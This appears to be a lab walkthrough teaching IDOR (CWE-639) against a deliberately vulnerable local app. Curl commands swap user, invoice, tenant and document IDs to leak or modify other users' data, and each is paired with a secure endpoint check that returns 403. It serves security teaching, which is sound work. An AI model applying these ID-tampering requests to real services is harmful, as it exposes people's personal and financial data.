# Walkthrough: Beginner -> Intermediate (CWE-639)

## Base URL

`http://localhost:3000`

## Step 0: Login And Capture Token

```bash
TOKEN=$(curl -s -X POST http://localhost:3000/auth/login \
  -H 'content-type: application/json' \
  -d '{"email":"alice@acme.local","password":"Password123!"}' | jq -r .token)

echo $TOKEN
```

If you do not use `jq`, copy token manually from response JSON.

---

## Beginner Track

### Scenario 1: Read Another User's Profile (IDOR Read)

Request your own profile first:

```bash
curl -s http://localhost:3000/api/vuln/users/1/profile -H "Authorization: Bearer $TOKEN"
```

Now change only `1 -> 2`:

```bash
curl -s http://localhost:3000/api/vuln/users/2/profile -H "Authorization: Bearer $TOKEN"
```

Expected: data leak.

Secure check:

```bash
curl -s -i http://localhost:3000/api/secure/users/2/profile -H "Authorization: Bearer $TOKEN"
```

Expected: `403 Forbidden`.

### Scenario 2: Read Another User's Invoice (IDOR Read)

```bash
curl -s http://localhost:3000/api/vuln/invoices/1001 -H "Authorization: Bearer $TOKEN"
curl -s http://localhost:3000/api/vuln/invoices/2001 -H "Authorization: Bearer $TOKEN"
```

Expected: second request leaks cross-tenant invoice data.

Secure check:

```bash
curl -s -i http://localhost:3000/api/secure/invoices/2001 -H "Authorization: Bearer $TOKEN"
```

Expected: `403 Forbidden`.

### Scenario 3: Modify Another User's Address (IDOR Write)

```bash
curl -s -X PATCH http://localhost:3000/api/vuln/users/2/shipping-address \
  -H "Authorization: Bearer $TOKEN" \
  -H 'content-type: application/json' \
  -d '{"shippingAddress":"999 Evil Street"}'
```

Expected: update succeeds despite targeting another user.

Secure check:

```bash
curl -s -i -X PATCH http://localhost:3000/api/secure/users/2/shipping-address \
  -H "Authorization: Bearer $TOKEN" \
  -H 'content-type: application/json' \
  -d '{"shippingAddress":"999 Evil Street"}'
```

Expected: `403 Forbidden`.

---

## Intermediate Track

### Scenario 4: Multi-Tenant Breakout via Path Manipulation

Login as analyst:

```bash
TOKEN_ANALYST=$(curl -s -X POST http://localhost:3000/auth/login \
  -H 'content-type: application/json' \
  -d '{"email":"dave-analyst@globex.local","password":"Password123!"}' | jq -r .token)
```

Fetch own tenant report:

```bash
curl -s http://localhost:3000/api/vuln/tenants/globex/reports/rpt-globex-1 -H "Authorization: Bearer $TOKEN_ANALYST"
```

Try other tenant report by changing URL identifiers:

```bash
curl -s http://localhost:3000/api/vuln/tenants/acme/reports/rpt-acme-1 -H "Authorization: Bearer $TOKEN_ANALYST"
```

Expected: report access may succeed in vulnerable flow.

Secure check:

```bash
curl -s -i http://localhost:3000/api/secure/tenants/acme/reports/rpt-acme-1 -H "Authorization: Bearer $TOKEN_ANALYST"
```

Expected: `403 Cross-tenant access denied`.

### Scenario 5: UUID Is Not Authorization

Login as Alice and try document IDs.

```bash
curl -s http://localhost:3000/api/vuln/documents/4a870e0c-0f4c-40ee-a12c-8f336f84d84f/download -H "Authorization: Bearer $TOKEN"
curl -s http://localhost:3000/api/vuln/documents/98f7722f-d8f7-462b-8b2b-bf484f8f2ffd/download -H "Authorization: Bearer $TOKEN"
```

Expected: second request leaks another tenant's file despite UUID.

Secure check:

```bash
curl -s -i http://localhost:3000/api/secure/documents/98f7722f-d8f7-462b-8b2b-bf484f8f2ffd/download -H "Authorization: Bearer $TOKEN"
```

Expected: `403 Forbidden`.

---

## Debrief

For each scenario, document:
- vulnerable endpoint and parameter
- request used to exploit
- impact (PII, financial data, cross-tenant)
- fixed endpoint result
- root cause in authorization logic
